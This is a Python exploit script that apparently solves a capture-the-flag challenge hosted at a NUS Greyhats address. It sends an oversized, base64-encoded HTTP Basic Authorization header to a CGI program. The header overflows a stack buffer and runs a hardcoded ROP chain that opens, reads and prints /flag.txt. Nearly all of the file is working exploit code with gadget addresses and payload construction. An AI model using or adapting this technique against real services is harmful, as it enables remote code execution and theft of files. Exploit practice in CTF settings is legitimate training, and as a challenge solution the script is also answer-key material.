#!/usr/bin/env python3
import base64
import re
import socket
import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


POP_RDI = 0x403265
POP_RSI = 0x405F45
POP_RDX_RBX = 0x484767
POP_RAX_RDX_RBX = 0x484766
MOV_QWORD_RBX_RAX_POP = 0x48CA68

OPEN = 0x4556F0
READ = 0x455820
WRITE = 0x4558C0

FAKE_THROW_SITE = 0x40A42E
HEADER = 0x48F0FB
HEADER_NEWLINE = 0x48F113
BSS = 0x4CAA00
BUF = 0x4CAB00


def build_payload():
    chain = []

    # The normal stdio header is buffered and lost when the ROP chain crashes,
    # so emit a valid CGI header with write(1, ...).
    chain += [POP_RDI, 1, POP_RSI, HEADER, POP_RDX_RBX, 25, 0, WRITE]
    chain += [POP_RDI, 1, POP_RSI, HEADER_NEWLINE, POP_RDX_RBX, 1, 0, WRITE]

    # Write "/flag.txt" into writable static storage.
    chain += [POP_RAX_RDX_RBX, int.from_bytes(b"/flag.tx", "little"), 0, BSS]
    chain += [
        MOV_QWORD_RBX_RAX_POP,
        int.from_bytes(b"t\0\0\0\0\0\0\0", "little"),
        0,
        BSS + 8,
    ]
    chain += [MOV_QWORD_RBX_RAX_POP, 0, 0, 0]

    chain += [POP_RDI, BSS, POP_RSI, 0, POP_RDX_RBX, 0, 0, OPEN]
    chain += [POP_RDI, 3, POP_RSI, BUF, POP_RDX_RBX, 0x80, 0, READ]
    chain += [POP_RDI, 1, POP_RSI, BUF, POP_RDX_RBX, 0x80, 0, WRITE]

    rop = b"".join(p64(x) for x in chain)
    data = bytearray(b"A" * 0x158 + rop)

    data[0x108:0x110] = b"C" * 8
    data[0x110:0x118] = b"B" * 8
    data[0x118:0x120] = p64(FAKE_THROW_SITE)

    while len(data) % 3:
        data += b"P"

    return "Basic " + base64.b64encode(data).decode() + "!!!!"


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "challs.nusgreyhats.org"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 32367
    payload = build_payload()
    request = (
        f"GET /index.cgi HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        f"Authorization: {payload}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()

    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(request)
        response = b""
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk

    body = response.split(b"\r\n\r\n", 1)[-1].rstrip(b"\0")
    match = re.search(rb"grey\{[^}]+\}", body)
    print(match.group(0).decode() if match else body.decode("latin1", "replace"))


if __name__ == "__main__":
    main()
